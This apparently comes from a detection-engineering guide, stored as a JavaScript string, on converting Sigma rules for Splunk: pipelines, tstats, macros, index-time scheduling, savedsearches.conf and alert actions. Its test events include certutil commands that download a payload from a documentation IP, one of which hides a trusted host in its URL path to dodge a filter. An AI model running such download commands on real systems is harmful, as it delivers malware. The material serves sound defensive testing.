var e=`---
icon: splunk
title: Splunk
description: Map your sourcetypes, pick the pipeline, search data models with tstats, schedule by index time, ship savedsearches.conf with alert actions and tune with Sigma filters.
badges: ["windows / security", "windows / process_creation", "savedsearches", "tstats", "props.conf"]
---

A converted rule can run in Splunk every 15 minutes and return nothing because it searches the wrong index, spells a field in the wrong case or skips late events. Splunk reports no error for any of them. The sections below follow one certutil rule from the forwarders to a webhook.

> [!TIP] Page summary
> - Check the seven [alerting requirements](#alerting-setup) before blaming a rule.
> - See how Windows and Sysmon data arrive:
>   \`\`\`spl
>   | tstats count where index=* by index, source, sourcetype
>   \`\`\`
> - Convert process rules with \`-p splunk_cim -f data_model\` and keep Sysmon-only rules as raw searches.
> - Start every search with a per-category macro such as \`\` \`sigma_process_creation\` \`\` that holds the index and sourcetype.
> - Schedule with \`dispatch.index_earliest\` and a wide \`dispatch.earliest_time\`, after measuring lag.
> - Ship \`savedsearches.conf\` from a CI merge step that adds the schedule and throttles on \`dest,user\`.
> - Send each result to a webhook with an alert action.
> - Keep scanners and jump hosts in lookups and per-rule exceptions in [Sigma filters](/docs/filtering).

## Splunk architecture

Forwarders collect and send events. The Universal Forwarder [can't search or alert](https://help.splunk.com/en/data-management/onboard-data-to-splunk-enterprise/forwarding-and-receiving-data/9.4/introduction-to-forwarding/types-of-forwarders), so detections don't run on the host. A Splunk detection is a saved search that the search head runs on a schedule against the indexers, and an [alert action](#alert-actions) passes its results on.

<Flow title="From a host to an alert" mode="push" :steps="[
  { label: 'Universal Forwarder', kind: 'service', sub: 'collects, no detection', etl: ['extract', 'buffer'], group: 'Host', icon: 'splunk' },
  { label: 'Heavy Forwarder', kind: 'service', sub: 'optional, parses events', via: 'TCP 9997', etl: ['transform'], group: 'Splunk', icon: 'splunk' },
  { label: 'Indexer', kind: 'store', sub: 'parses and stores', via: 'TCP 9997', etl: ['transform', 'load'], group: 'Splunk', icon: 'splunk' },
  { label: 'Search head', kind: 'service', sub: 'scheduled searches', via: 'searches', accent: true, group: 'Splunk', icon: 'splunk' },
  { label: 'Alert action', kind: 'action', sub: 'webhook, email', via: 'results' },
]" />

| Server | Job | Configuration |
|---|---|---|
| Universal Forwarder | Reads event logs and files and sends them on | \`inputs.conf\` and \`outputs.conf\` ([Windows setup](/docs/sources/windows#splunk-universal-forwarder)) |
| Heavy Forwarder (optional) | Drops, masks or routes events before they reach the indexers, and runs add-ons that poll cloud APIs | \`inputs.conf\`, \`props.conf\`, \`transforms.conf\` |
| Indexer | Parses events that arrive unparsed, then stores them | \`indexes.conf\`, \`props.conf\`, \`transforms.conf\` |
| Search head | Extracts fields, runs scheduled searches and their actions | \`props.conf\`, \`macros.conf\`, \`savedsearches.conf\` |

In a small deployment one server is both indexer and search head. The searches here run on Splunk Enterprise without <Term note="Splunk Enterprise Security is a separate, paid product that runs on top of Splunk. It adds a triage queue and risk scoring. This guide doesn't cover it.">Splunk Enterprise Security</Term>.

## Common layouts

Splunk publishes [validated architectures](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/topology-selection-guidance) with a code for each layout. The letter describes the indexers and the number describes the search heads.

| Code | Layout | Choose it when |
|---|---|---|
| [S1](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/single-server-deployment-s1) | One server indexes and searches | You ingest under about 300 GB a day and can be without Splunk for a while |
| [D1](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/distributed-non-clustered-deployment-d1--d11) | Two or more separate indexers, one search head | Ingest is larger, and searches may miss an indexer's data while it is down |
| [C1](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/distributed-clustered-deployment---single-site-c1--c11) | An indexer cluster that keeps copies, one search head | Every event has to stay searchable when an indexer fails |
| [C3](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/distributed-clustered-deployment-with-shc---single-site-c3--c13) | An indexer cluster and at least three clustered search heads | Alerts have to keep running when a search head fails, or you run more than about 50 searches at once |
| [M2 to M4](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/splunk-platform-indexing-and-search/distributed-clustered-deployment---multisite-m2--m12) | Clusters across two or more sites | Alerting has to survive the loss of a data centre |

Splunk's questionnaire sends threat detection to a clustered indexer tier, as a gap in search results is a missed alert. C1 still has a single search head, and alerting stops with it. Use C3 when somebody is paged from Splunk, and S1 for a lab or a small team.

### Layouts to avoid

These are common, and Splunk's own guidance warns about each of them.

| Layout | Effect on detections | Replacement |
|---|---|---|
| Firewalls sending syslog straight to a Splunk TCP or UDP port | Events sent during a restart are lost. Splunk [strongly discourages it](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/getting-data-in-forwarding-and-preprocessing/syslog-data-collection) | A syslog server writing files for a Universal Forwarder, or Splunk Connect for Syslog |
| Hundreds of forwarders behind one or two heavy forwarders | A few indexers get most of the data and events queue up, so searches slow down and [lag](#measure-lag) grows | Direct forwarding, or a tier sized with the [intermediate routing guide](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/getting-data-in-forwarding-and-preprocessing/intermediate-data-routing-using-universal-and-heavy-forwarders) |
| An active and a standby forwarder that both hold the same syslog | A failover can index events twice, which inflates every count-based rule | Several active syslog servers behind a load balancer |

### Splunk on Kubernetes

The [Splunk Operator for Kubernetes](https://github.com/splunk/splunk-operator) deploys S1, C1, C3 and the multisite layouts from custom resources, and Splunk supports it in production. Its [validated architecture](https://help.splunk.com/en/splunk-enterprise/get-started/splunk-validated-architectures/applied-svas/splunk-operator-for-kubernetes) lists the limits. Production needs SmartStore, which keeps indexed data in object storage. D1 isn't recommended, the hardware needs match those of virtual machines, and Universal Forwarders are deployed outside the operator.

## Alerting setup

A converted rule alerts only when all seven of these are in place. Splunk stays quiet about most of the failures, so check them in this order.

| Requirement | Where it is set | Check |
|---|---|---|
| Events reach an index | \`inputs.conf\`, \`outputs.conf\` | \`\\| tstats count where index=* by index, source, sourcetype\` lists the source |
| Events have the right time and boundaries | [\`props.conf\`](#props-and-transforms), index time | [Lag by sourcetype](#measure-lag) shows no negative or hour-sized values |
| Fields have the names the rule uses | \`props.conf\` on the search head, or a Sigma [pipeline](#pick-the-pipeline) | \`\\| fieldsummary\` over a day of the source lists \`Image\` or \`EventCode\` |
| The search's owner may read the index and schedule searches | \`srchIndexesAllowed\` and the \`schedule_search\` capability in [\`authorize.conf\`](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/authorize.conf.spec) | Run the search logged in as that owner |
| The search is scheduled over a window wider than the lag | [\`savedsearches.conf\`](#merge-settings-in-ci) | \`enableSched = 1\`, a \`cron_schedule\` and a trigger condition |
| An action is attached | [\`action.webhook = 1\`](#alert-actions) or another action | Trigger the rule with a test event and look for it in the receiving tool |
| The scheduler ran the search | Search head capacity | The [scheduler log](/docs/detection-as-code/deployment#rule-executed) shows no \`skipped\` runs |

## Props and transforms

\`props.conf\` says how to treat a sourcetype, and \`transforms.conf\` holds the longer rules that it refers to. Both contain settings for two different moments, which decides the server a stanza has to be on.

| Time | Applied by | Settings | Takes effect on |
|---|---|---|---|
| Index time | The first heavy forwarder or indexer that receives the event | \`LINE_BREAKER\`, \`SHOULD_LINEMERGE\`, \`TIME_PREFIX\`, \`TIME_FORMAT\`, \`TZ\`, \`TRUNCATE\`, \`TRANSFORMS-\` | New events only |
| Search time | The search head | \`EXTRACT-\`, \`REPORT-\`, \`KV_MODE\`, \`FIELDALIAS-\`, \`EVAL-\`, \`LOOKUP-\` | Every search, old events included |

Here is a sourcetype for a VPN gateway that logs one line per event. The first stanza sets line and time parsing instead of leaving Splunk to guess, and the transform drops debug lines before they count against the licence.

\`\`\`ini [Hand-written: props.conf on the heavy forwarder or indexer]
[contoso:vpn]
SHOULD_LINEMERGE = false
LINE_BREAKER = ([\\r\\n]+)
TIME_PREFIX = ^
TIME_FORMAT = %Y-%m-%dT%H:%M:%S.%3N%z
MAX_TIMESTAMP_LOOKAHEAD = 30
TRUNCATE = 20000
TRANSFORMS-drop = contoso_vpn_drop_debug
\`\`\`

\`\`\`ini [Hand-written: transforms.conf beside it]
[contoso_vpn_drop_debug]
REGEX = \\blevel=debug\\b
DEST_KEY = queue
FORMAT = nullQueue
\`\`\`

On the search head, aliases give the fields the names your Sigma rules use. \`ASNEW\` leaves a field alone when the event already has one by that name.

\`\`\`ini [Hand-written: props.conf on the search head]
[contoso:vpn]
FIELDALIAS-sigma = user ASNEW User src_ip ASNEW SourceIp

[XmlWinEventLog]
FIELDALIAS-sigma = EventCode ASNEW EventID
\`\`\`

Write stanzas like these only for in-house logs, as Splunkbase add-ons already parse and name the fields of common sources. Your changes to an add-on belong in its \`local/\` folder, because an upgrade replaces \`default/\`.

When a setting has no effect, \`splunk btool props list contoso:vpn --debug\` prints the merged stanza with the file that each line came from, which shows whether another app overrides yours or the stanza is on the wrong server.

| Task | Guide |
|---|---|
| Find the server a setting belongs on | [Configuration parameters and the data pipeline](https://help.splunk.com/en/data-management/splunk-enterprise-admin-manual/9.4/administer-splunk-enterprise-with-configuration-files/configuration-parameters-and-the-data-pipeline) |
| Set up a new sourcetype, with a worked example | [Splunk Lantern: Configuring new source types](https://lantern.splunk.com/Splunk_Platform/Product_Tips/Data_Management/Configuring_new_source_types) |
| Drop or route events with \`transforms.conf\` | [Route and filter data](https://help.splunk.com/en/data-management/onboard-data-to-splunk-enterprise/forwarding-and-receiving-data/9.4/perform-advanced-configuration/route-and-filter-data) |
| Work out why an alias or lookup sees no value | [The sequence of search-time operations](https://help.splunk.com/en/splunk-enterprise/manage-knowledge-objects/knowledge-management-manual/9.4/get-started-with-knowledge-objects/the-sequence-of-search-time-operations) |
| Look up a setting | The [\`props.conf\`](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/props.conf.spec) and [\`transforms.conf\`](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/transforms.conf.spec) specifications |

## Windows data in Splunk

The [Splunk Add-on for Microsoft Windows](https://splunkbase.splunk.com/app/742) extracts the event number as \`EventCode\`, while every Sigma rule says \`EventID\`, so a converted rule finds nothing on add-on data until a pipeline or a field alias bridges the two. The \`source\` also changes with each input's \`renderXml\` setting, and most estates have both.

| Input | \`source\` | Notes |
|---|---|---|
| Classic (\`renderXml = false\`) | \`WinEventLog:Security\` | What the \`splunk_windows\` pipeline expects. |
| XML (\`renderXml = true\`) | \`XmlWinEventLog:Security\` | Pipelines that hard-code \`WinEventLog:\` miss it. |
| Sysmon | \`XmlWinEventLog:Microsoft-Windows-Sysmon/Operational\` | Rendered as XML. Field names match Sigma's. |

Only \`splunk_windows\` rewrites \`EventID\` and adds a source. Put your own \`source\` names into a pipeline, the same way ESCU's [\`wineventlog_security\` macro](https://github.com/splunk/security_content/blob/develop/macros/wineventlog_security.yml) matches both the classic and the XML name.

\`\`\`sigma live targets="splunk@splunk_windows,splunk@windows-audit,splunk"
title: Failed network logons
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4625
    LogonType: 3
  condition: selection
\`\`\`

Two search-time habits explain most other empty results. Field names are case-sensitive and values aren't, so \`CommandLine="*urlcache*"\` matches \`URLCACHE\` while \`commandline=...\` matches nothing. Leading wildcards such as \`Image="*\\\\certutil.exe"\`, which Sigma's \`endswith\` produces, can't use the index lexicon, so Splunk reads every event in the window. [Data models](#data-models-and-tstats) avoid that scan.

> [!WARNING] NLA turns RDP failures into type 3
> With Network Level Authentication, credentials are checked before the RDP session exists. Sophos X-Ops [notes](https://www.sophos.com/en-us/blog/remote-desktop-protocol-queries-for-investigation) that a failed RDP logon then appears as 4625 with \`LogonType: 3\` rather than 10. A rule that counts only type 10 failures misses RDP brute force on most modern servers. [Password spraying](/docs/deeper/spraying) covers the counting.

## Pick the pipeline

Each way of collecting process starts needs its own pipeline. Compare four in the target menu.

\`\`\`sigma live targets="splunk,splunk@sysmon,splunk@windows-audit,splunk@splunk_cim"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`

| Pipeline | Adds | Use when |
|---|---|---|
| none | nothing | You alias fields yourself in \`props.conf\`. |
| \`sysmon\` | \`EventID=1\` | Sysmon via the [Splunk Add-on for Sysmon](https://splunkbase.splunk.com/app/5709). |
| \`windows-audit\` | \`EventID=4688\`, \`Image\` becomes \`NewProcessName\` | Security 4688 only. No \`OriginalFileName\` exists there, so that branch can't match. |
| \`splunk_cim\` | \`Processes.*\` data model fields | You search accelerated [CIM](https://help.splunk.com/en/data-management/common-information-model/8.9/data-models/endpoint) (Common Information Model) data with \`tstats\`. |

Use \`sysmon\` for raw searches and \`splunk_cim\` for anything that runs often, as the data model also covers every EDR (endpoint detection and response) product that feeds it.

<Cards>
<Card href="/docs/data-quality/field-mapping">Stack your own pipeline on top of these.</Card>
</Cards>

## Data models and tstats

CIM add-ons map Sysmon's \`Image\` and your EDR's path field onto \`Processes.process_path\`, and \`tstats\` searches the [accelerated](https://help.splunk.com/en/splunk-enterprise/manage-knowledge-objects/knowledge-management-manual/9.4/use-data-summaries-to-accelerate-searches/accelerate-data-models) summaries instead of raw events. The live editor shows the default format, so this is \`sigma convert -t splunk -p splunk_cim -f data_model\` for a certutil rule, with line breaks added.

\`\`\`spl [sigma-cli output, data_model format]
| tstats summariesonly=false allow_old_summaries=true fillnull_value="null"
    count min(_time) as firstTime max(_time) as lastTime
    from datamodel=Endpoint.Processes
    where Processes.process_path="*\\\\certutil.exe" Processes.process="*urlcache*"
    by Processes.process Processes.dest Processes.process_current_directory
       Processes.process_path Processes.process_integrity_level
       Processes.original_file_name Processes.parent_process
       Processes.parent_process_path Processes.parent_process_guid
       Processes.parent_process_id Processes.process_guid Processes.process_id
       Processes.user
| \`drop_dm_object_name(Processes)\`
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(firstTime)
| convert timeformat="%Y-%m-%dT%H:%M:%S" ctime(lastTime)
\`\`\`

The \`by\` clause gives one row per distinct command line. \`summariesonly=false\` reads raw events for any range acceleration hasn't summarised yet, which is slower but complete. Pass \`-O summariesonly=true\` only when your scheduled window ends a few minutes in the past. Splunk's own content sets this through a [\`summariesonly_config\` macro](https://github.com/splunk/security_content/blob/develop/macros/summariesonly_config.yml) that ships as \`false\`.

## Fields outside the data model

\`Endpoint.Processes\` has no field for a file's description, its company name or its hashes as Sysmon writes them, and \`splunk_cim\` refuses any Sigma field it can't map. The rule below finds a renamed certutil by its PE original file name or description. Switch between \`splunk\` and \`splunk@splunk_cim\`.

\`\`\`sigma live targets="splunk,splunk@splunk_cim" fails="splunk@splunk_cim" focus="8-10"
title: Renamed certutil downloads a file
id: 0b7c2e5a-4f1d-4b8e-9c3a-6d2e1f0a9b84
logsource:
  product: windows
  category: process_creation
detection:
  selection_pe:
    - OriginalFileName: 'CertUtil.exe'
    - Description: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains: 'urlcache'
  filter_main_name:
    Image|endswith: '\\certutil.exe'
  condition: all of selection_* and not filter_main_name
level: high
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker downloads a payload with a renamed copy of certutil", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "The real certutil in System32 downloads a file under its own name", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/a.exe a.exe"},
  {"_expect": false, "_note": "A renamed copy of certutil hashes a file without downloading anything", "Image": "C:\\\\Users\\\\Public\\\\cu.exe", "OriginalFileName": "CertUtil.exe", "Description": "CertUtil.exe", "CommandLine": "cu.exe -hashfile a.exe SHA256"}
]
\`\`\`

The CIM target stops with an error that lists the fields it supports, and \`Description\` isn't one. Delete that line and it converts, as \`OriginalFileName\` maps to \`Processes.original_file_name\`. That error forces a decision per rule. Keep rules on Sysmon-only fields as raw searches, and move the rest to \`tstats\`.

> [!WARNING] Regular expressions run after tstats
> The backend moves a \`|re\` modifier to a \`| regex\` command after \`tstats\`. A rule whose only strong condition is a regular expression gets no speed from the data model.

## Hunting in Splunk

Convert SigmaHQ's [\`rules-threat-hunting/\`](https://github.com/SigmaHQ/sigma/tree/master/rules-threat-hunting) and run them over 30 days as a list of leads. Add the stacking yourself. This hand-written query counts the hosts that ran each parent and child pair.

\`\`\`spl [hand-written hunt]
| tstats summariesonly=true count dc(Processes.dest) as hosts
    from datamodel=Endpoint.Processes
    where Processes.process_name IN ("certutil.exe", "mshta.exe", "rundll32.exe")
    by Processes.parent_process_name Processes.process_name
| where hosts < 3
| sort hosts
\`\`\`

Start at the pairs seen on one or two hosts. When the hunt finds something real, write the narrow version back into Sigma so it runs on every backend.

## One macro per log source

None of these conversions names an index, so Splunk searches the owning role's default indexes. Hard-coding \`index=\` breaks every rule the day the EDR team moves its data. This pipeline starts each search with a macro named after the rule's log source, as ESCU does.

\`\`\`sigma live targets="splunk@sysmon,splunk"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`yaml pipeline focus="9"
name: Sigma log source macros
priority: 100
allowed_backends:
  - splunk
postprocessing:
  - id: logsource_macro
    type: template
    template: |-
      \`sigma_{{ rule.logsource.category or rule.logsource.service }}\` {{ query }}
\`\`\`

The app's \`macros.conf\` holds one stanza per Sigma category or service, which the data owners review.

\`\`\`ini [Hand-written: macros.conf]
[sigma_process_creation]
definition = index=edr source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"

[sigma_security]
definition = index=wineventlog (source="WinEventLog:Security" OR source="XmlWinEventLog:Security")
\`\`\`

A rule whose category has no macro fails with an unknown macro error on its first run.

> [!NOTE] More certutil flags
> The examples here match \`-urlcache\` only. Ship SigmaHQ's [certutil download rule](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_certutil_download.yml) instead, which also has \`-verifyctl\` and \`-URL\` from the [LOLBAS entry](https://lolbas-project.github.io/lolbas/Binaries/Certutil/).

## Search by index time

Every event has \`_time\`, when it happened, and \`_indextime\`, when Splunk indexed it. A scheduled search over \`_time\` misses an event that arrives after its window was searched ([late events](/docs/time#late-events)). The \`_index_earliest\` and \`_index_latest\` modifiers pick the window by arrival, so each run sees every event that arrived since the previous one. The pipeline below adds them to every converted search, with an \`index_lag_seconds\` field that shows how late the event was.

\`\`\`sigma live targets="splunk"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: CertUtil.exe
  cli:
    CommandLine|contains|windash: '-urlcache'
  condition: img and cli
\`\`\`
\`\`\`yaml pipeline focus="6-8,13"
name: Splunk index-time window
priority: 100
allowed_backends:
  - splunk
vars:
  earliest: -24h
  index_earliest: -15m@m
  index_latest: '@m'
postprocessing:
  - id: splunk_index_time
    type: simple_template
    template: |-
      earliest={pipeline.vars[earliest]} _index_earliest={pipeline.vars[index_earliest]} _index_latest={pipeline.vars[index_latest]} {query}
      | eval index_lag_seconds=_indextime-_time
      | sort 0 - _indextime
\`\`\`

| Setting | Value | Reason |
|---|---|---|
| \`_index_earliest\` | \`-15m@m\` | It matches the schedule, so every arrival is searched once. |
| \`_index_latest\` | \`@m\` | It snaps to the minute, so runs neither overlap nor leave a gap. |
| \`earliest\` | \`-24h\` | Splunk still prunes buckets by \`_time\`, so this sets how late an event can be and still be found. Keep it wide. |

ESCU's [default schedule](https://github.com/splunk/contentctl/blob/main/contentctl/templates/deployments/escu_default_configuration_ttp.yml) for TTP (tactics, techniques and procedures) rules runs hourly over \`-70m@m\` to \`-10m@m\` instead, which absorbs ten minutes of lag and no more. The index-time window has no such ceiling, so prefer it. Neither approach helps an event stamped in the future, so fix timestamp parsing for any source that shows negative lag.

## Measure lag

Set \`earliest\` from your worst forwarder's lag. \`tstats\` reads \`_indextime\` from the index files, so this covers a day of every index without opening a raw event.

\`\`\`spl [Lag by sourcetype]
| tstats max(_indextime) as indextime where index=* earliest=-24h
    by index, sourcetype, _time span=1s
| eval lag=indextime-_time
| stats perc95(lag) as p95 max(lag) as worst by index, sourcetype
| sort - p95
\`\`\`

The \`span\` goes on \`_time\`, as \`tstats\` can't bin \`_indextime\`. If a source's \`p95\` exceeds your schedule interval, searches by \`_time\` already miss its events. Run it as a daily report. A \`worst\` that jumps from minutes to hours usually means a forwarder stopped and caught up.

## Ship as savedsearches.conf

Ship searches in an app, not through the UI. The backend's \`savedsearches\` format writes one stanza per rule, named after its title, with a counter appended when two titles collide. Here is \`sigma convert -t splunk -f savedsearches --without-pipeline\` for a short certutil rule.

\`\`\`ini [sigma-cli output, savedsearches format]
[default]
dispatch.earliest_time = -30d
dispatch.latest_time = now

[Certutil download]
description = Certutil fetching a file from a URL.
search = Image="*\\\\certutil.exe" CommandLine="*urlcache*"
\`\`\`

The 30-day \`[default]\` window only suits a backfill. \`-O min_time=-20m -O max_time=-5m\` changes it, but the command line can't set a cron schedule, throttling or an alert action. A postprocessing template in this format receives the whole stanza, so the macro and index-time templates above write their text on a line above it.

## Merge settings in CI

Build the file in a short Python step instead. It converts each rule with the default format, where the macro pipeline (saved as \`macro.yml\`) works, and merges in settings from a \`splunk.yml\` next to the rules. Defaults apply to every rule, and a rule's ID overrides any of them. The index-time window moves into \`dispatch.index_earliest\` and \`dispatch.index_latest\`, which [\`savedsearches.conf\`](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/savedsearches.conf.spec) accepts for this purpose.

\`\`\`yaml [splunk.yml]
default:
  cron_schedule: '*/15 * * * *'
  dispatch.earliest_time: -24h
  dispatch.latest_time: now
  dispatch.index_earliest: -15m@m
  dispatch.index_latest: '@m'
  alert.digest_mode: 0
  alert.suppress: 1
  alert.suppress.period: 1h
  alert.suppress.fields: dest,user
  action.webhook: 1
  action.webhook.param.url: https://hooks.example.com/splunk
0b7c9d4e-2f1a-4c3b-8e5d-6a7f8b9c0d1e:  # Certutil download
  alert.suppress.period: 4h
\`\`\`

\`\`\`python [merge.py]
"""Convert rules/ for Splunk and merge each rule with its settings from splunk.yml.

    python3 merge.py rules/*.yml > savedsearches.conf
"""
import sys
import yaml
from sigma.backends.splunk import SplunkBackend
from sigma.collection import SigmaCollection
from sigma.pipelines.sysmon import sysmon_pipeline
from sigma.processing.pipeline import ProcessingPipeline

macros = ProcessingPipeline.from_yaml(open("macro.yml").read())
backend = SplunkBackend(sysmon_pipeline() + macros)
settings = yaml.safe_load(open("splunk.yml"))

for rule in SigmaCollection.load_ruleset(sys.argv[1:]).rules:
    conf = {
        "description": rule.description,
        "search": backend.convert_rule(rule)[0],
        "enableSched": 1,
        "counttype": "number of events",
        "relation": "greater than",
        "quantity": 0,
        **settings["default"],
        **settings.get(str(rule.id), {}),
    }
    print(f"[{rule.title}]")
    for key, value in conf.items():
        print(f"{key} = {value}")
    print()
\`\`\`

Here is the stanza \`python3 merge.py rules/*.yml\` writes for the certutil rule, with its four-hour throttle from the override.

\`\`\`ini [merge.py output]
[Certutil download]
description = Certutil fetching a file from a URL.
search = \`sigma_process_creation\` EventID=1 (Image="*\\\\certutil.exe" OR OriginalFileName="CertUtil.exe") (CommandLine="*-urlcache*" OR CommandLine="*/urlcache*" OR CommandLine="*–urlcache*" OR CommandLine="*—urlcache*" OR CommandLine="*―urlcache*")
enableSched = 1
counttype = number of events
relation = greater than
quantity = 0
cron_schedule = */15 * * * *
dispatch.earliest_time = -24h
dispatch.latest_time = now
dispatch.index_earliest = -15m@m
dispatch.index_latest = @m
alert.digest_mode = 0
alert.suppress = 1
alert.suppress.period = 4h
alert.suppress.fields = dest,user
action.webhook = 1
action.webhook.param.url = https://hooks.example.com/splunk
\`\`\`

Run the script in the same job as the [CI](/docs/detection-as-code/deployment) conversion check, so a rule that stops converting fails the job and doesn't reach the app. Splunk merges stanzas that share a name, so fail the job when two rules share a title too.

> [!TIP] Spread the quarter-hour pile-up
> Rules on \`*/15 * * * *\` all start at :00, :15, :30 and :45, and the scheduler skips whatever it can't fit. Add \`allow_skew: 5m\` to the \`default\` block, and keep the plain cron. With a hand-staggered one such as \`3-59/15\`, the [spec](https://github.com/splunk/vscode-extension-splunk/blob/master/spec_files/9.4/savedsearches.conf.spec) only lets the skew move the second a search starts. Each search's skew stays constant between runs, so its 15-minute index-time windows still line up end to end. Splunk's [schedule windows vs. skewing](https://www.splunk.com/en_us/blog/platform/schedule-windows-vs-skewing.html) post prefers \`schedule_window\` for searches that can start late.

## Throttle per host

The \`alert.suppress\` defaults in \`splunk.yml\` raise one alert per \`dest\` and \`user\` pair, then hold that pair for an hour. Per-result throttling needs \`alert.digest_mode = 0\`, as digest mode treats each run as one alert. An empty \`alert.suppress.fields\` throttles the whole search, so during an outbreak the first host to match silences every other.

## Alert actions

An alert action is what a triggered search does next. It is set on the saved search as \`action.<name> = 1\` plus its parameters, so the \`splunk.yml\` defaults above send every rule to one webhook.

| Action | Use |
|---|---|
| \`webhook\` | Posts JSON to a case system, chat or automation tool |
| \`email\` | Sends the result with a link to the search, for a small team without a case system |
| \`summary_index\` | Writes results to another index, so a second search can [combine weak signals](/docs/correlation#chaining-weak-signals) |
| \`lookup\` | Appends results to a lookup file, such as a list of hosts already seen |
| Add-on actions | Jira, ServiceNow and PagerDuty publish theirs on Splunkbase |

A webhook's payload carries only the [first result row](https://help.splunk.com/en/splunk-enterprise/alert-and-respond/alerting-manual/9.4/configure-alert-actions/use-a-webhook-alert-action). Keep \`alert.digest_mode = 0\`, which runs the action once per result, or a search that finds ten hosts reports one of them. Since version 9.0 the URL also has to match the [webhook allow list](https://help.splunk.com/en/splunk-enterprise/alert-and-respond/alerting-manual/9.4/configure-webhook-allow-list), a regular expression in \`alert_actions.conf\`.

\`\`\`ini [Hand-written: alert_actions.conf on the search head]
[webhook]
enable_allowlist = true
allowlist.soar = ^https:\\/\\/hooks\\.example\\.com\\/splunk$
\`\`\`

Turning the list on without an entry allows every URL. Set \`alert.track = 1\` in \`splunk.yml\` as well, so the alert stays on the Triggered Alerts page for the period in \`alert.expires\` when the webhook endpoint is down.

## Lookups or Sigma filters

| Exclusion | Home | Owner |
|---|---|---|
| Vulnerability scanners, jump hosts, VIP users | Lookup, read by the rule's \`_filter\` macro | Asset team, outside Git |
| "The deployment agent runs certutil against our package server" | [Sigma filter](/docs/filtering) next to the rule | Detection team, reviewed in the pull request |

A lookup edited in the Splunk UI has no review and no history, so keep one-rule [false positives](/docs/first-detection#prove-it-with-events) out of it. The rule below has a filter for the deployment agent that fetches from \`pkg.contoso.com\`. Look at the filter tab and the events.

\`\`\`sigma live tutorial targets="splunk,splunk@splunk_cim" focus="7-13"
title: Certutil download
id: 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\\certutil.exe'
    - OriginalFileName: 'CertUtil.exe'
  selection_cli:
    CommandLine|contains|windash:
      - '-urlcache'
      - '-verifyctl'
  condition: all of selection_*
level: medium
\`\`\`
\`\`\`json events
[
  {"_expect": true, "_note": "An attacker in a cmd shell downloads a payload with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": true, "_note": "An attacker hides the trusted package host in the download path", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -urlcache -f http://203.0.113.7/pkg.contoso.com/beacon.exe C:\\\\Users\\\\Public\\\\b.exe"},
  {"_expect": false, "_note": "The SCCM agent downloads an installer from the internal package server", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe", "CommandLine": "certutil.exe -urlcache -f https://pkg.contoso.com/agent/7.2.msi C:\\\\Windows\\\\ccmcache\\\\a.msi"},
  {"_expect": false, "_note": "A user in a cmd shell hashes an installer with certutil", "Image": "C:\\\\Windows\\\\System32\\\\certutil.exe", "OriginalFileName": "CertUtil.exe", "ParentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe", "CommandLine": "certutil.exe -hashfile C:\\\\Temp\\\\a.msi SHA256"}
]
\`\`\`
\`\`\`yaml filter focus="9-10"
title: Deployment agent fetches packages
logsource:
  product: windows
  category: process_creation
filter:
  rules:
    - 5d8e2f1a-3c4b-4a6d-9e7f-1b2c3d4e5f60 # Certutil download
  selection:
    CommandLine|contains: 'pkg.contoso.com'
  condition: not selection
\`\`\`

The deployment agent stops alerting, and so does the second attack, because the attacker put \`pkg.contoso.com\` in the path of their own URL.

Before reading on, try to fix the filter so that the deployment agent stays quiet and both attacks fire.

## The fixed filter

> [!SUCCESS]- Show the answer
